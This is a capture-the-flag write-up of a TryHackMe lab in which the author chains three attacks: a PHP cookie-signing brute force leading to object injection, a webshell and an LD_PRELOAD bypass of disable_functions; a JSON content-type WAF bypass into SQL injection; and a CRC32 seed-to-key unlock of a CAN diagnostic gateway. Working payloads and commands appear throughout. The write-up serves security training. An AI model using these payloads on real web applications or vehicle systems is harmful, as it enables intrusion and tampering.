# SQ9: Dashing Through the CAN-mas

**Platform:** TryHackMe  
**Event:** Sidequests 2026 — Advent of Cyber 2026  
**Difficulty:** Insane  
**Category:** Boot2Root / PHP Object Injection / SQL Injection / Automotive Security  
**Points:** 120 XP  
**Collectible:** Compass  
**Room:** SQ9: Dashing Through the CAN-mas

> This write-up documents the investigation of Cypher Creek Mountain Operations in SQ9: Dashing Through the CAN-mas. The challenge combines a PHP signed-cookie object injection, a Flask registry SQL injection caused by a content-type parser mismatch, and a CAN bus diagnostic gateway protected by a weak CRC32-based security routine. All testing was performed within the authorized TryHackMe lab environment.

## Overview

SQ9: Dashing Through the CAN-mas is the ninth Sidequest of Advent of Cyber 2026. The challenge focuses on a fleet management environment where compromised digital infrastructure affects connected vehicles and their supporting systems.

The investigation is divided into three layers. The first involves PeakBoard, a PHP dashboard that can be exploited through a signed-cookie object injection. The second involves a Flask fleet registry where a content-type parser mismatch allows SQL injection past the web application firewall. The final layer moves to a CAN-over-TCP bridge, where a diagnostic gateway uses a predictable CRC32-based key derivation routine.

Each layer provides the access or information required to progress to the next stage.

## Challenge Details

| Property | Value |
|---|---|
| Challenge | SQ9: Dashing Through the CAN-mas |
| Platform | TryHackMe |
| Category | Boot2Root |
| Difficulty | Insane |
| Points | 120 XP |
| Estimated duration | 120 minutes |
| Total flags | 3 |
| Collectible | Compass |
| Required for SQ10 | Yes |

## Attack Path

### 1. Layer One — PeakBoard and the Signed Cookie

PeakBoard was a PHP 8.2 dashboard running on box1. It stored user preferences in a `pb_prefs` cookie.

The cookie was not plain data. It used the following format:

```text
base64(hmac_sha256_hex(KEY, body) + "." + zlib(body))
```

The body contained a serialized PHP object. If a valid cookie could be signed, PHP would unserialize the supplied object, creating a PHP Object Injection vulnerability.

**Recovering the signing key**

The signing key was built from `APP_SECRET` and a two-hexadecimal-character `RUNTIME_KEY` nonce.

The static application secret was exposed in a configuration backup:

```text
pb_f83a1d2e9c7b4a5f6d8e1c3b7a9d2f4e
```

The runtime nonce changed for each lease and could have any of 256 possible values.

The application no longer set a `pb_prefs` cookie on the first visit, so there was no cookie to capture and brute-force offline. Instead, I generated a signed cookie for each possible nonce and sent the candidates to the application. Only the cookie using the current runtime nonce passed signature verification and was unserialized.

The gadget chain used a `BatchProcessor` object containing a `CacheWarmer`. The `CacheWarmer` destructor wrote a file, allowing a PHP webshell to be created.

The payload logic was:

```python
shell = b'<?php if(isset($_POST["c"])){ eval(base64_decode($_POST["c"])); } ?>'

cw = b'O:11:"CacheWarmer":2:{' + prot(b"storePath") + s(b"/var/www/html") \
   + prot(b"entryKey") + s(b"pbx.php") + b'}'

payload = b'O:14:"BatchProcessor":2:{' + prot(b"handler") + cw \
   + prot(b"pending") + s(shell) + b'}'

for i in range(256):
    body = zlib.compress(payload)
    key = BASE + ("%02x" % i).encode()
    sig = hmac.new(key, body, hashlib.sha256).hexdigest().encode()
    cookie = base64.b64encode(sig + b"." + body)

    requests.get(
        URL,
        headers={"Cookie": "pb_prefs=" + quote(cookie)}
    )
```

This dropped `pbx.php` into the web root.

**Bypassing PHP restrictions**

The PHP environment had `disable_functions` enabled and `open_basedir` restrictions. The working execution primitive used a small shared object loaded through `LD_PRELOAD` and triggered by `mail()`, which invoked the available sendmail process.

The shared-object constructor executed the command stored in the `PBCMD` environment variable:

```c
__attribute__((constructor)) void run() {
    unsetenv("LD_PRELOAD");
    system(getenv("PBCMD"));
}
```

The PHP webshell set the environment variables and triggered `mail()`:

```php
putenv("PBCMD=id > /tmp/x 2>&1; chmod 666 /tmp/x");
putenv("LD_PRELOAD=/tmp/gc/evil.so");
@mail("a@localhost","s","b");
putenv("LD_PRELOAD=");
```

This provided command execution as `www-data`.

**Obtaining root and Flag 1**

I inspected `/entrypoint.sh`, which exposed the root password and the credentials also used by the registry's `svc_waf` account:

```text
Nx_W@F_Acc3ss!_8832
```

Since `su` required a pseudo-terminal, I used a `pty.fork` helper to obtain an interactive session, switched to root and read:

```text
/flag.txt
```

The first flag was:

```text
THM{ch41n3d_pr1m1t1v3s_b34t_p0cs}
```

### 2. Layer Two — The Registry That Trusts the Content Type

The Creek Fleet Registry was a Flask application on a neighbouring host, reachable from box1 at:

```text
10.10.10.2
```

I logged in with the credentials recovered from the first layer:

```text
svc_waf:Nx_W@F_Acc3ss!_8832
```

The registry dashboard searched devices and services. A WAF implemented as a `before_request` hook inspected query strings and form, text and XML request bodies for SQL keywords such as:

```text
OR, AND, UNION, -- , ||, LIKE
```

Requests containing those patterns were rejected with `WAF_DENY`.

However, the WAF did not inspect an `application/json` body. The endpoints read their search parameter from `request.values`, which included the JSON body, while the WAF treated JSON as a different request type and skipped it.

This parser mismatch allowed the same `service` parameter that was blocked in a query string or form body to reach the SQL query when sent as JSON.

I sent the following request to the diagnostics endpoint:

```bash
curl -s -b cookies -H 'Content-Type: application/json' \
  -X POST --data '{"service":"x'"'"' UNION SELECT 1,2,3,4,5,6-- -"}' \
  http://10.10.10.2:8080/api/diagnostics
```

The query used six columns, with the second column rendered as a readable string. I then enumerated the SQLite database.

The tables included:

```text
internal_services
waf_bypass_flags
network_zones
```

To list the tables:

```sql
"x' UNION SELECT 1,(SELECT group_concat(name) FROM sqlite_master WHERE type='table'),3,4,5,6-- -"
```

To retrieve the flag:

```sql
"x' UNION SELECT 1,group_concat(flag),3,4,5,6 FROM waf_bypass_flags-- -"
```

The second flag was:

```text
THM{c0nt3nt_typ3_waf_byp4ss3d}
```

### 3. Layer Three — The CAN Bus and CRC32 Security

The `network_zones` table identified a management segment:

```text
10.10.20.0/24
```

The service list identified a CAN-over-TCP bridge at:

```text
10.10.20.3:29536
```

Box1 could only route its own subnet. Since the registry bridged the two zones, I added a route through it:

```bash
ip route add 10.10.20.0/24 via 10.10.10.2
```

The CAN bus then became reachable.

**Understanding the CAN frames**

Frames on the bridge were twelve bytes on the wire: a four-byte big-endian arbitration ID followed by eight data bytes. ISO-TP handled messages longer than one frame.

The bus also contained background traffic. To isolate the diagnostic gateway, I sent requests to a diagnostic ID and read replies on its response ID, which was the request ID plus eight.

Probing identifiers `0x7E0` through `0x7E7` with a UDS `SecurityAccess` seed request identified the gateway at `0x7E7`. Other ECUs responded as well, but rejected the key; these were decoys using a real signature scheme.

**Exploiting the CRC32 seed-to-key routine**

The gateway used a predictable seed-to-key calculation:

```text
key = crc32(seed)
```

I first entered the extended diagnostic session, then requested the seed and calculated the key:

```python
send([0x02, 0x10, 0x03])

seed = request([0x02, 0x27, 0x01])
key = struct.pack(">I", zlib.crc32(seed))

send([0x06, 0x27, 0x02] + key)
```

The positive response indicated that the first security level was unlocked.

The `ReadMemoryByAddress` service required a second security level, so I repeated the process using sub-functions `0x03` and `0x04`.

**Reading the gateway memory and Flag 3**

With both levels granted, I used UDS service `0x23` to read memory.

The address-and-length format `0x14` represented one size byte and four address bytes. I read the low memory region in small chunks and kept the diagnostic session active with `TesterPresent`.

The flag was present in plaintext at address `0x2000`. The read request was:

```python
send(
    [0x06, 0x23, 0x14]
    + struct.pack(">I", 0x2000)
    + bytes([0x40])
)
```

This read `0x40` bytes starting at `0x2000`.

The third flag was:

```text
THM{d14g_m0dul3_pwn3d_g4t3w4y}
```

## Flag

| # | Flag |
|---|---|
| 1 | `THM{ch41n3d_pr1m1t1v3s_b34t_p0cs}` |
| 2 | `THM{c0nt3nt_typ3_waf_byp4ss3d}` |
| 3 | `THM{d14g_m0dul3_pwn3d_g4t3w4y}` |

## Key Lessons

- **PHP Object Injection:** Never unserialize untrusted data. Use safer data formats and validate integrity with securely managed secrets.
- **Cookie Signing:** Static secrets and small nonce spaces can make signed-cookie protections vulnerable to brute-force attempts.
- **PHP Runtime Restrictions:** Disabling selected PHP functions is not a complete isolation boundary for the underlying operating system.
- **Content-Type Parser Mismatch:** Security filters must inspect requests using the same parsing rules as the application.
- **SQL Injection:** Use parameterised queries rather than inserting untrusted values into SQL statements.
- **CAN Bus Security:** Diagnostic services should be isolated and protected against unauthorised access.
- **Seed-to-Key Authentication:** A public CRC32 calculation is not a secure authentication mechanism. Use cryptographically strong challenge-response protocols with secret keys.
- **Automotive Security:** Vulnerabilities in vehicle management infrastructure and diagnostic gateways can have implications beyond conventional IT systems.

## Completion

SQ9: Dashing Through the CAN-mas involved three connected layers: a PHP dashboard, a Flask fleet registry and a CAN diagnostic gateway.

The first layer used a signed-cookie PHP object injection to reach root. The second used a JSON content-type parser mismatch to bypass the WAF and exploit SQL injection. The final layer exposed a CAN gateway protected by a predictable CRC32 seed-to-key routine, allowing its memory to be read.

Successfully recovered **3/3 flags**, earning 120 points and collecting the Compass. Completing SQ9 also satisfied the requirement for unlocking SQ10.

**SQ9: Dashing Through the CAN-mas — Completed.**

---

*Write-up by LordKraken*
